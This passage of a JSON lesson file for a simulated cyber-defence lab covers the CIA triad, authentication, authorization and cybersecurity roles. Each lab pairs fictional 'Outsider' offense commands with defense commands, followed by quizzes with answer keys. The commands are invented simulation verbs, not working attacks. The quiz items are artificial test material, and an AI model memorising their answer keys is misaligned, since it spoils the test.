      "tools": [
       "File Verification Tool",
       "Activity History"
      ],
      "technique": "Integrity",
      "command": "verify-files --target=tool-history",
      "command info": "Examines the selected files so the Outsider can determine which records are usable and worth targeting. Then, retrieves recorded changes so the Outsider can learn how the target records are being modified and monitored.",
      "activity log": "Medical file verification completed & Report change history checked",
      "dashboard": "One medical file is NOT VERIFIED. Change history is OFF."
     },
     {
      "step": 4,
      "action": "Check services & Check storage",
      "actor": "Outsider",
      "tools": [
       "Service Monitor",
       "Storage Console"
      ],
      "technique": "Availability",
      "command": "check-service --target=monitor-console",
      "command info": "Checks the backup service so the Outsider can determine whether recovery infrastructure is available and potentially targetable. Then, examines available storage so the Outsider can identify capacity constraints that could be exploited to disrupt backups.",
      "activity log": "Service status checked & Storage status checked",
      "dashboard": "Backup service is OFFLINE. Storage is nearly FULL."
     },
     {
      "step": 5,
      "action": "Test emergency",
      "actor": "Outsider",
      "tools": [
       "Emergency Records Panel"
      ],
      "technique": "Availability",
      "command": "test-emergency --target=panel",
      "command info": "Tests emergency recovery so the Outsider can learn how resilient the target records are to disruption.",
      "activity log": "Emergency access test completed",
      "dashboard": "Emergency recovery is NOT READY."
     },
     {
      "step": 6,
      "action": "Show CIA",
      "actor": "Outsider",
      "tools": [
       "Service Monitor"
      ],
      "technique": "CIA Triad",
      "command": "check-cia --target=monitor",
      "command info": "Assesses confidentiality, integrity, and availability so the Outsider can identify which security property is easiest to compromise.",
      "activity log": "CIA weakness assessment completed",
      "dashboard": "The CIA Triad is AT RISK."
     }
    ],
    "completion": [
     "View private & Show hidden",
     "Check protection & Check accuracy",
     "Verify files & Check changes",
     "Check services & Check storage",
     "Test emergency",
     "Show CIA"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Protect medical & Protect private",
      "actor": "Security Officer",
      "tools": [
       "File Protection Manager",
       "Security Officer"
      ],
      "technique": "Confidentiality",
      "command": "apply-protection --target=manager",
      "command info": "Uses apply-protection to protect medical reports, strengthening the environment so the Outsider cannot use the identified weakness to gain or retain access. Then, uses apply-protection to protect private reports, strengthening the environment so the Outsider cannot use the identified weakness to gain or retain access.",
      "activity log": "Medical reports protected, Private reports protected & Security Officer secured",
      "dashboard": "Reports are PROTECTED. Private files are PROTECTED."
     },
     {
      "step": 2,
      "action": "Verify reports & Check accuracy",
      "actor": "Records Officer",
      "tools": [
       "Verification Console",
       "Records Officer"
      ],
      "technique": "Integrity",
      "command": "verify-files --target=console",
      "command info": "Verifies the selected files so defenders can confirm that protected records remain trustworthy after an incident. Then, uses verify-integrity to check accuracy, strengthening the environment so the Outsider cannot use the identified weakness to gain or retain access.",
      "activity log": "All reports verified, Report accuracy checked & Records Officer secured",
      "dashboard": "Reports are VERIFIED. The report was CORRECTED."
     },
     {
      "step": 3,
      "action": "Enable history & Start backup",
      "actor": "Records Officer & IT Manager",
      "tools": [
       "Activity Log Manager",
       "Service Manager",
       "IT Manager"
      ],
      "technique": "Integrity & Availability",
      "command": "enable-tracking --target=manager",
      "command info": "Enables change tracking so unauthorized modifications can be detected and investigated. Then, starts the backup service so recovery operations can resume and protected copies remain available.",
      "activity log": "File change tracking enabled & Backup service started & IT Manager secured",
      "dashboard": "Change tracking is ON. Backup service is ONLINE."
     },
     {
      "step": 4,
      "action": "Free storage & Create emergency",
      "actor": "IT Manager",
      "tools": [
       "Storage Manager",
       "Recovery Console"
      ],
      "technique": "Availability",
      "command": "clean-storage --target=manager-console",
      "command info": "Clears designated unnecessary storage so enough capacity remains for reliable backup and recovery operations. Then, creates a protected recovery copy so defenders can restore information if an attacker deletes or corrupts the original.",
      "activity log": "Unused files cleaned & Emergency backup created",
      "dashboard": "Storage status is HEALTHY. Emergency backup is COMPLETE."
     },
     {
      "step": 5,
      "action": "Test recovery",
      "actor": "IT Manager",
      "tools": [
       "Recovery Console"
      ],
      "technique": "Availability",
      "command": "test-recovery --target=console",
      "command info": "Tests recovery of the selected records so defenders can confirm that usable copies can be restored after data loss.",
      "activity log": "Recovery test completed",
      "dashboard": "Recovery test PASSED."
     },
     {
      "step": 6,
      "action": "Final CIA",
      "actor": "Security Officer",
      "tools": [
       "Defense Terminal"
      ],
      "technique": "CIA Triad",
      "command": "check-cia --target=terminal",
      "command info": "Uses check-cia-status to final cia check, strengthening the environment so the Outsider cannot use the identified weakness to gain or retain access.",
      "activity log": "Final CIA status checked",
      "dashboard": "CIA Triad is PROTECTED."
     }
    ],
    "completion": [
     "Protect medical & Protect private",
     "Verify reports & Check accuracy",
     "Enable history & Start backup",
     "Free storage & Create emergency",
     "Test recovery",
     "Final CIA"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What does Confidentiality protect?",
      "options": {
       "A": "Information from unauthorized access",
       "B": "System storage space",
       "C": "Backup speed",
       "D": "File size"
      },
      "answer": "A"
     },
     {
      "q": "What does Integrity make sure about data?",
      "options": {
       "A": "It remains accurate and trustworthy",
       "B": "It is always hidden",
       "C": "It uses more storage",
       "D": "It is always deleted"
      },
      "answer": "A"
     },
     {
      "q": "What does Availability mean?",
      "options": {
       "A": "Systems and data are available when needed",
       "B": "Files are always private",
       "C": "Users have full access",
       "D": "Reports cannot be changed"
      },
      "answer": "A"
     },
     {
      "q": "Which CIA principle is supported by backups?",
      "options": {
       "A": "Availability",
       "B": "Confidentiality",
       "C": "Integrity",
       "D": "Authentication"
      },
      "answer": "A"
     },
     {
      "q": "Why should file changes be recorded?",
      "options": {
       "A": "To help protect data integrity",
       "B": "To use more storage",
       "C": "To hide reports",
       "D": "To disable recovery"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Confidentiality",
      "definition": "Keeping information private from unauthorized people"
     },
     {
      "term": "Integrity",
      "definition": "Keeping information accurate and trustworthy"
     },
     {
      "term": "Availability",
      "definition": "Keeping systems and information accessible when needed"
     },
     {
      "term": "CIA Triad",
      "definition": "Confidentiality, Integrity, and Availability"
     }
    ],
    "shortQuestions": [
     "What does Confidentiality protect?",
     "Why is data Integrity important?",
     "Why are backups important for Availability?"
    ]
   }
  },
  {
   "id": "WK-3-L1",
   "title": "AUTHENTICATION: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "User",
    "Security Analyst",
    "Security Officer",
    "Authentication Server",
    "Login Screen",
    "Password Manager",
    "Mobile Phone",
    "OTP Console",
    "Biometric Scanner",
    "MFA Control Panel",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Authentication Scenario",
    "description": "This lab walks through an easy authentication scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider checks whether an account uses a password, a second factor, or biometric authentication and identifies weak authentication protection. Defense: the security team strengthens account authentication by using strong knowledge, possession, biometric, and multi-factor methods. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Find account → execute find-account --type=user → use the result to advance the attack.",
     "Step 2: Check password → execute check-password --target=account → use the result to advance the attack.",
     "Step 3: Check second factor → execute check-second-factor --target=account → use the result to advance the attack.",
     "Step 4: Check phone factor → execute check-possession --target=phone → use the result to advance the attack.",
     "Step 5: Check biometric → execute check-biometric --target=account → use the result to advance the attack.",
     "Step 6: Check MFA → execute check-mfa --target=account → use the result to advance the attack.",
     "Step 7: Review authentication → execute show-authentication --target=account → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Set password → execute enable-password --target=account → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Add possession factor → execute enable-otp --target=mobile → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Add biometric → execute enable-biometric --target=account → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Enable MFA → execute enable-mfa --target=account --factors=2 → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Test authentication → execute test-authentication --target=account → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Final authentication check → execute check-authentication --target=account → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Find account & Check password",
      "actor": "Outsider",
      "tools": [
       "Login Screen",
       "Authentication Server",
       "Security Dashboard"
      ],
      "technique": "Authentication",
      "command": "find-account --target=login-server",
      "command info": "Finds the user account and checks whether authentication uses a knowledge factor such as a password or PIN.",
      "activity log": "User account found & Password authentication checked & Security Dashboard checked",
      "dashboard": "The account uses password authentication."
     },
     {
      "step": 2,
      "action": "Check second factor",
      "actor": "Outsider",
      "tools": [
       "Authentication Server",
       "OTP Console"
      ],
      "technique": "Something You Have",
      "command": "check-second-factor --target=otp-console",
      "command info": "Checks whether the account uses a possession factor such as a mobile phone or OTP.",
      "activity log": "Second authentication factor checked",
      "dashboard": "No second factor is enabled."
     },
     {
      "step": 3,
      "action": "Check possession & Biometric",
      "actor": "Outsider",
      "tools": [
       "Mobile Phone",
       "Biometric Scanner"
      ],
      "technique": "Something You Have & Something You Are",
      "command": "check-factors --target=phone-scanner",
      "command info": "Checks whether the user has a physical possession factor and whether biometric authentication is available.",
      "activity log": "Mobile factor checked & Biometric authentication checked",
      "dashboard": "Phone verification is OFF. Biometric authentication is OFF."
     },
     {
      "step": 4,
      "action": "Check MFA",
      "actor": "Outsider",
      "tools": [
       "MFA Control Panel",
       "Authentication Server"
      ],
      "technique": "Multi-Factor Authentication",
      "command": "check-mfa --target=control-panel",
      "command info": "Checks whether two or more authentication methods are combined to provide stronger account protection.",
      "activity log": "MFA status checked",
      "dashboard": "MFA is OFF."
     },
     {
      "step": 5,
      "action": "Review authentication",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Importance of Authentication",
      "command": "show-authentication --target=dashboard",
      "command info": "Displays the account authentication state so the Outsider can identify whether stronger authentication is needed.",
      "activity log": "Authentication status displayed",
      "dashboard": "The account needs stronger authentication protection."
     }
    ],
    "completion": [
     "Find account & Check password",
     "Check second factor",
     "Check possession & Biometric",
     "Check MFA",
     "Review authentication"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Set password",
      "actor": "Security Officer",
      "tools": [
       "Login Screen",
       "Password Manager",
       "Security Officer"
      ],
      "technique": "Something You Know",
      "command": "enable-password --target=account",
      "command info": "Enables knowledge-based authentication using a password for the account.",
      "activity log": "Password authentication enabled & Security Officer secured",
      "dashboard": "Password authentication is ACTIVE."
     },
     {
      "step": 2,
      "action": "Add possession factor",
      "actor": "Security Officer",
      "tools": [
       "Mobile Phone",
       "OTP Console",
       "Security Officer"
      ],
      "technique": "Something You Have",
      "command": "enable-otp --target=mobile",
      "command info": "Adds an OTP sent to a registered mobile phone as a possession factor.",
      "activity log": "OTP verification enabled & Mobile phone registered",
      "dashboard": "OTP verification is ACTIVE."
     },
     {
      "step": 3,
      "action": "Add biometric",
      "actor": "Security Officer",
      "tools": [
       "Biometric Scanner",
       "Authentication Server"
      ],
      "technique": "Something You Are",
      "command": "enable-biometric --target=account",
      "command info": "Adds biometric authentication using a unique physical attribute such as a fingerprint or face scan.",
      "activity log": "Biometric authentication enabled",
      "dashboard": "Biometric authentication is ACTIVE."
     },
     {
      "step": 4,
      "action": "Enable MFA",
      "actor": "Security Analyst",
      "tools": [
       "MFA Control Panel",
       "Authentication Server",
       "Security Analyst"
      ],
      "technique": "Multi-Factor Authentication",
      "command": "enable-mfa --target=account --factors=2",
      "command info": "Combines two or more authentication methods to provide stronger protection for the account.",
      "activity log": "MFA enabled & Security Analyst secured",
      "dashboard": "MFA is ACTIVE."
     },
     {
      "step": 5,
      "action": "Test authentication",
      "actor": "Security Analyst",
      "tools": [
       "Authentication Server",
       "MFA Control Panel"
      ],
      "technique": "Authentication",
      "command": "test-authentication --target=account",
      "command info": "Tests the account authentication process to confirm that the required verification methods work.",
      "activity log": "Authentication test completed",
      "dashboard": "Authentication test PASSED."
     },
     {
      "step": 6,
      "action": "Final authentication",
      "actor": "Security Officer",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Importance of Authentication",
      "command": "check-authentication --target=account",
      "command info": "Performs a final authentication check to confirm that stronger authentication is protecting the account.",
      "activity log": "Final authentication check completed",
      "dashboard": "Account authentication is PROTECTED."
     }
    ],
    "completion": [
     "Set password",
     "Add possession factor",
     "Add biometric",
     "Enable MFA",
     "Test authentication",
     "Final authentication"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "Which factor uses a password or PIN?",
      "options": {
       "A": "Something You Know",
       "B": "Something You Have",
       "C": "Something You Are",
       "D": "MFA"
      },
      "answer": "A"
     },
     {
      "q": "Which factor uses a mobile phone or security token?",
      "options": {
       "A": "Something You Know",
       "B": "Something You Have",
       "C": "Something You Are",
       "D": "Password"
      },
      "answer": "B"
     },
     {
      "q": "Which factor uses a fingerprint or face scan?",
      "options": {
       "A": "Something You Know",
       "B": "Something You Have",
       "C": "Something You Are",
       "D": "OTP"
      },
      "answer": "C"
     },
     {
      "q": "What uses two or more authentication methods?",
      "options": {
       "A": "MFA",
       "B": "Password",
       "C": "Biometric",
       "D": "PIN"
      },
      "answer": "A"
     },
     {
      "q": "Why is MFA more secure?",
      "options": {
       "A": "It uses multiple checks",
       "B": "It removes passwords",
       "C": "It needs no verification",
       "D": "It gives full access"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Something You Know",
      "definition": "Authentication using a password, PIN or security question"
     },
     {
      "term": "Something You Have",
      "definition": "Authentication using a phone, token, smart card or USB key"
     },
     {
      "term": "Something You Are",
      "definition": "Authentication using biometric physical attributes"
     },
     {
      "term": "MFA",
      "definition": "Authentication using two or more verification methods"
     }
    ],
    "shortQuestions": [
     "What is authentication?",
     "What is Something You Have authentication?",
     "Why does MFA provide stronger protection?"
    ]
   }
  },
  {
   "id": "WK-3-L2",
   "title": "AUTHORIZATION: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Teacher",
    "Student",
    "Access Manager",
    "Security Officer",
    "Authorization Server",
    "User Directory",
    "Permission Manager",
    "RBAC Control Panel",
    "ABAC Policy Panel",
    "Access Request Screen",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Authorization Scenario",
    "description": "This lab walks through an easy authorization scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider reviews what an authenticated user can access and looks for excessive permissions. Defense: the security team applies Role-Based Access Control (RBAC), Attribute-Based Access Control (ABAC), permissions, access rights, and the Principle of Least Privilege. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Find authenticated user → execute find-user --status=authenticated → use the result to advance the attack.",
     "Step 2: Check role → execute show-role --user=employee → use the result to advance the attack.",
     "Step 3: Check permissions → execute show-permissions --user=employee → use the result to advance the attack.",
     "Step 4: Check attributes → execute show-attributes --user=employee → use the result to advance the attack.",
     "Step 5: Check access rules → execute check-access-policy --type=ABAC → use the result to advance the attack.",
     "Step 6: Find extra access → execute find-excess-permissions --user=employee → use the result to advance the attack.",
     "Step 7: Show authorization status → execute show-authorization --user=employee → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Check role → execute apply-role --user=teacher --role=teacher → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Set permissions → execute set-permissions --role=teacher --type=needed → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Set ABAC rules → execute apply-attributes --type=department,location,device,time → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Remove extra access → execute revoke-permissions --type=unnecessary → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Test access → execute test-access --type=authorized → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Final authorization check → execute check-authorization --type=least-privilege → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Find authenticated user",
      "actor": "Outsider",
      "tools": [
       "Authorization Server",
       "User Directory",
       "Security Dashboard"
      ],
      "technique": "Authorization",
      "command": "find-user --target=directory",
      "command info": "Finds an authenticated user so the Outsider can review what that user may access.",
      "activity log": "Authenticated user found & Authorization Server checked & Security Dashboard checked",
      "dashboard": "An authenticated employee account was found."
     },
     {
      "step": 2,
      "action": "Check role & Permissions",
      "actor": "Outsider",
      "tools": [
       "User Directory",
       "Permission Manager"
      ],
      "technique": "Role-Based Access Control (RBAC)",
      "command": "show-role --target=directory-permissions",
      "command info": "Checks the user's job role and associated permissions to identify whether the account has more access than needed.",
      "activity log": "User role reviewed & Permissions reviewed",
      "dashboard": "The employee role has access to several resources."
     },
     {
      "step": 3,
      "action": "Check attributes",
      "actor": "Outsider",
      "tools": [
       "ABAC Policy Panel",
       "Access Request Screen"
      ],
      "technique": "Attribute-Based Access Control (ABAC)",
      "command": "show-attributes --target=policy-request",
      "command info": "Reviews attributes such as department, location, device, and time that can be used in an ABAC access decision.",
      "activity log": "User attributes reviewed & Access request checked",
      "dashboard": "Department, location, device and time attributes are available for policy checks."
     },
     {
      "step": 4,
      "action": "Find extra access",
      "actor": "Outsider",
      "tools": [
       "Permission Manager",
       "Security Dashboard"
      ],
      "technique": "Permissions and Access Rights & Least Privilege",
      "command": "find-excess-permissions --target=manager",
      "command info": "Checks whether the user has permissions beyond those required for the job.",
      "activity log": "Access rights reviewed",
      "dashboard": "Unnecessary permissions were found."
     },
     {
      "step": 5,
      "action": "Show authorization",
      "actor": "Outsider",
      "tools": [
       "Authorization Server",
       "Security Dashboard"
      ],
      "technique": "Authorization",
      "command": "show-authorization --target=server",
      "command info": "Displays the authorization state so the Outsider can identify excessive access.",
      "activity log": "Authorization status displayed",
      "dashboard": "Authorization needs stronger access restrictions."
     }
    ],
    "completion": [
     "Find authenticated user",
     "Check role & Permissions",
     "Check attributes",
     "Find extra access",
     "Show authorization"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Set role",
      "actor": "Access Manager",
      "tools": [
       "RBAC Control Panel",
       "User Directory",
       "Access Manager"
      ],
      "technique": "Role-Based Access Control (RBAC)",
      "command": "apply-role --target=teacher",
      "command info": "Assigns permissions according to the user's job role, such as allowing a teacher to enter grades while students can view them.",
      "activity log": "Teacher role assigned & Access Manager secured",
      "dashboard": "Role-based access is ACTIVE."
     },
     {
      "step": 2,
      "action": "Set permissions",
      "actor": "Access Manager",
      "tools": [
       "Permission Manager",
       "RBAC Control Panel"
      ],
      "technique": "Permissions and Access Rights",
      "command": "set-permissions --target=teacher --type=needed",
      "command info": "Sets only the permissions needed for the user's role, such as read, write, modify, delete, or execute where authorized.",
      "activity log": "Required permissions saved",
      "dashboard": "Only required permissions are assigned."
     },
     {
      "step": 3,
      "action": "Set ABAC rules",
      "actor": "Security Officer",
      "tools": [
       "ABAC Policy Panel",
       "Authorization Server",
       "Security Officer"
      ],
      "technique": "Attribute-Based Access Control (ABAC)",
      "command": "apply-attributes --target=policy --type=department-location-device-time",
      "command info": "Applies access rules based on attributes such as department, location, device, and time of access.",
      "activity log": "ABAC policy saved & Security Officer secured",
      "dashboard": "Attribute-based access rules are ACTIVE."
     },
     {
      "step": 4,
      "action": "Remove extra access",
      "actor": "Access Manager",
      "tools": [
       "Permission Manager",
       "Security Dashboard"
      ],
      "technique": "Principle of Least Privilege",
      "command": "revoke-permissions --target=employee --type=unnecessary",
      "command info": "Removes unnecessary privileges so users have only the minimum access required to perform their jobs.",
      "activity log": "Unnecessary permissions removed",
      "dashboard": "Least privilege is APPLIED."
     },
     {
      "step": 5,
      "action": "Test access",
      "actor": "Security Officer",
      "tools": [
       "Access Request Screen",
       "Authorization Server"
      ],
      "technique": "Authorization",
      "command": "test-access --target=server --type=authorized",
      "command info": "Tests an access request to confirm that authorized access is allowed and unnecessary access is restricted.",
      "activity log": "Authorization test completed",
      "dashboard": "Authorized access is ALLOWED. Unnecessary access is DENIED."
     },
     {
      "step": 6,
      "action": "Final authorization",
      "actor": "Security Officer",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Authorization and Least Privilege",
      "command": "check-authorization --target=dashboard --type=least-privilege",
      "command info": "Performs a final authorization check to confirm that access rights match the user's required responsibilities.",
      "activity log": "Final authorization check completed",
      "dashboard": "Authorization is PROTECTED and access follows least privilege."
     }
    ],
    "completion": [
     "Set role",
     "Set permissions",
     "Set ABAC rules",
     "Remove extra access",
     "Test access",
     "Final authorization"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What does authorization decide?",
      "options": {
       "A": "What a user can access",
       "B": "Who the user is",
       "C": "User password",
       "D": "Biometric data"
      },
      "answer": "A"
     },
     {
      "q": "In RBAC, permissions are based on what?",
      "options": {
       "A": "Job role",
       "B": "Phone number",
       "C": "Password length",
       "D": "Face scan"
      },
      "answer": "A"
     },
     {
      "q": "Which can ABAC use to make access decisions?",
      "options": {
       "A": "User attributes",
       "B": "Only passwords",
       "C": "Only job titles",
       "D": "Only PINs"
      },
      "answer": "A"
     },
     {
      "q": "What does least privilege provide?",
      "options": {
       "A": "Minimum needed access",
       "B": "Full access",
       "C": "No user access",
       "D": "Shared access"
      },
      "answer": "A"
     },
     {
      "q": "Which is an example of a permission?",
      "options": {
       "A": "Read",
       "B": "Identity",
       "C": "Department",
       "D": "Location"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Authorization",
      "definition": "Determining what an authenticated user can access"
     },
     {
      "term": "RBAC",
      "definition": "Assigning permissions according to a person's job role"
     },
     {
      "term": "ABAC",
      "definition": "Making access decisions using attributes and security rules"
     },
     {
      "term": "Least Privilege",
      "definition": "Giving users only the minimum permissions required for their job"
     }
    ],
    "shortQuestions": [
     "What is authorization?",
     "How does RBAC assign permissions?",
     "What is the Principle of Least Privilege?"
    ]
   }
  },
  {
   "id": "WK-3-L3",
   "title": "ROLES IN CYBERSECURITY: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Security Analyst",
    "Security Engineer",
    "Ethical Hacker",
    "Incident Responder",
    "Digital Forensics Investigator",
    "Security Manager",
    "CISO",
    "Security Monitor",
    "Firewall Console",
    "SIEM Console",
    "Penetration Test Console",
    "Incident Response Console",
    "Forensics Workbench",
    "Security Policy Panel",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Cybersecurity Roles Scenario",
    "description": "This lab walks through an easy cybersecurity roles scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider observes a small organization's security work and identifies which cybersecurity responsibilities are important for monitoring, protection, testing, incident response, forensics, management, and security strategy. Defense: the security team assigns the right cybersecurity roles to monitor systems, design security technologies, legally test weaknesses, respond to incidents, preserve digital evidence, manage the security program, and guide long-term security strategy. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Check monitoring → execute check-role --role=security-analyst → use the result to advance the attack.",
     "Step 2: Check security technology → execute check-role --role=security-engineer → use the result to advance the attack.",
     "Step 3: Check security testing → execute check-role --role=ethical-hacker → use the result to advance the attack.",
     "Step 4: Check incident response → execute check-role --role=incident-responder → use the result to advance the attack.",
     "Step 5: Check digital evidence → execute check-role --role=digital-forensics-investigator → use the result to advance the attack.",
     "Step 6: Check security management → execute check-role --role=security-manager → use the result to advance the attack.",
     "Step 7: Check security strategy → execute check-role --role=CISO → use the result to advance the attack.",
     "Step 8: Show role coverage → execute show-role-coverage --type=cybersecurity → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Monitor systems → execute assign-role --role=security-analyst → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Design protection → execute assign-role --role=security-engineer → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Test legally → execute assign-role --role=ethical-hacker → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Respond to incident → execute assign-role --role=incident-responder → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Preserve evidence → execute assign-role --role=digital-forensics-investigator → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Manage program → execute assign-role --role=security-manager → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Set strategy → execute assign-role --role=CISO → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Final role check → execute check-role-coverage --type=cybersecurity → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Check monitoring role",
      "actor": "Outsider",
      "tools": [
       "Security Monitor",
       "SIEM Console",
       "Security Dashboard"
      ],
      "technique": "Security Analyst",
      "command": "check-role --target=monitor --role=security-analyst",
      "command info": "Checks whether a Security Analyst is responsible for monitoring systems, reviewing security logs, detecting threats, and responding to alerts.",
      "activity log": "Security Analyst role checked & SIEM Console checked & Security Dashboard checked",
      "dashboard": "Security monitoring responsibilities were reviewed."
     },
     {
      "step": 2,
      "action": "Check security technology role",
      "actor": "Outsider",
      "tools": [
       "Firewall Console",
       "Security Monitor"
      ],
      "technique": "Security Engineer",
      "command": "check-role --target=firewall --role=security-engineer",
      "command info": "Checks whether a Security Engineer is responsible for designing, implementing, and maintaining security technologies such as firewalls, IDS, IPS, and encryption systems.",
      "activity log": "Security Engineer role checked",
      "dashboard": "Security engineering responsibilities were reviewed."
     },
     {
      "step": 3,
      "action": "Check testing role",
      "actor": "Outsider",
      "tools": [
       "Penetration Test Console",
       "Security Dashboard"
      ],
      "technique": "Ethical Hacker (Penetration Tester)",
      "command": "check-role --target=test-console --role=ethical-hacker",
      "command info": "Checks whether an Ethical Hacker is authorized to test systems for vulnerabilities and weaknesses.",
      "activity log": "Ethical Hacker role checked",
      "dashboard": "Authorized security testing responsibilities were reviewed."
     },
     {
      "step": 4,
      "action": "Check response role",
      "actor": "Outsider",
      "tools": [
       "Incident Response Console",
       "Security Monitor"
      ],
      "technique": "Incident Responder",
      "command": "check-role --target=incident-console --role=incident-responder",
      "command info": "Checks whether an Incident Responder is responsible for recognizing attacks, limiting damage, and helping restore normal operations.",
      "activity log": "Incident Responder role checked",
      "dashboard": "Incident response responsibilities were reviewed."
     },
     {
      "step": 5,
      "action": "Check forensics role",
      "actor": "Outsider",
      "tools": [
       "Forensics Workbench",
       "Security Dashboard"
      ],
      "technique": "Digital Forensics Investigator",
      "command": "check-role --target=forensics --role=digital-forensics-investigator",
      "command info": "Checks whether a Digital Forensics Investigator collects, preserves, and analyzes digital evidence from computers, mobile devices, and network logs.",
      "activity log": "Digital Forensics Investigator role checked",
      "dashboard": "Digital evidence responsibilities were reviewed."
     },
     {
      "step": 6,
      "action": "Check management & strategy",
      "actor": "Outsider",
      "tools": [
       "Security Policy Panel",
       "Security Dashboard"
      ],
      "technique": "Security Manager & CISO",
      "command": "check-role --target=policy --role=security-manager-CISO",
      "command info": "Checks whether security leadership is responsible for policies, risk assessments, compliance, cybersecurity programs, budgets, and long-term security strategy.",
      "activity log": "Security Manager role checked & CISO role checked",
      "dashboard": "Security management and strategy responsibilities were reviewed."
     },
     {
      "step": 7,
      "action": "Show role coverage",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Roles in Cybersecurity",
      "command": "show-role-coverage --target=dashboard",
      "command info": "Displays the cybersecurity roles and responsibilities so the Outsider can identify which security functions are covered.",
      "activity log": "Cybersecurity role coverage displayed",
      "dashboard": "Cybersecurity roles cover monitoring, engineering, testing, response, forensics, management, and strategy."
     }
    ],
    "completion": [
     "Check monitoring role",
     "Check security technology role",
     "Check testing role",
     "Check response role",
     "Check forensics role",
     "Check management & strategy",
     "Show role coverage"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Monitor systems",
      "actor": "Security Analyst",
      "tools": [
       "Security Monitor",
       "SIEM Console",
       "Security Analyst"
      ],
      "technique": "Security Analyst",
      "command": "assign-role --target=monitor --role=security-analyst",
      "command info": "Assigns the Security Analyst to monitor systems and networks, review security logs, investigate alerts, and recommend security improvements.",
      "activity log": "Security Analyst assigned & Monitoring activated",
      "dashboard": "Security Analyst responsibilities are ACTIVE."
     },
     {
      "step": 2,
      "action": "Design protection",
      "actor": "Security Engineer",
      "tools": [
       "Firewall Console",
       "Security Monitor",
       "Security Engineer"
      ],
      "technique": "Security Engineer",
      "command": "assign-role --target=firewall --role=security-engineer",
      "command info": "Assigns the Security Engineer to design, implement, and maintain security technologies such as firewalls, IDS, IPS, and encryption systems.",
      "activity log": "Security Engineer assigned & Security technologies reviewed",
      "dashboard": "Security engineering responsibilities are ACTIVE."
     },
     {
      "step": 3,
      "action": "Test legally",
      "actor": "Ethical Hacker",
      "tools": [
       "Penetration Test Console",
       "Security Engineer"
      ],
      "technique": "Ethical Hacker (Penetration Tester)",
      "command": "assign-role --target=test-console --role=ethical-hacker",
      "command info": "Assigns an Ethical Hacker to legally attempt to identify vulnerabilities and weaknesses before criminals can exploit them.",
      "activity log": "Ethical Hacker assigned & Authorized testing enabled",
      "dashboard": "Authorized penetration testing is ACTIVE."
     },
     {
      "step": 4,
      "action": "Respond to incident",
      "actor": "Incident Responder",
      "tools": [
       "Incident Response Console",
       "Security Monitor",
       "Incident Responder"
      ],
      "technique": "Incident Responder",
      "command": "assign-role --target=incident-console --role=incident-responder",
      "command info": "Assigns the Incident Responder to recognize attacks, limit damage, restore normal operations, and recommend ways to prevent similar incidents.",
      "activity log": "Incident Responder assigned & Response process activated",
      "dashboard": "Incident response responsibilities are ACTIVE."
     },
     {
      "step": 5,
      "action": "Preserve evidence",
      "actor": "Digital Forensics Investigator",
      "tools": [
       "Forensics Workbench",
       "Incident Response Console"
      ],
      "technique": "Digital Forensics Investigator",
      "command": "assign-role --target=forensics --role=digital-forensics-investigator",
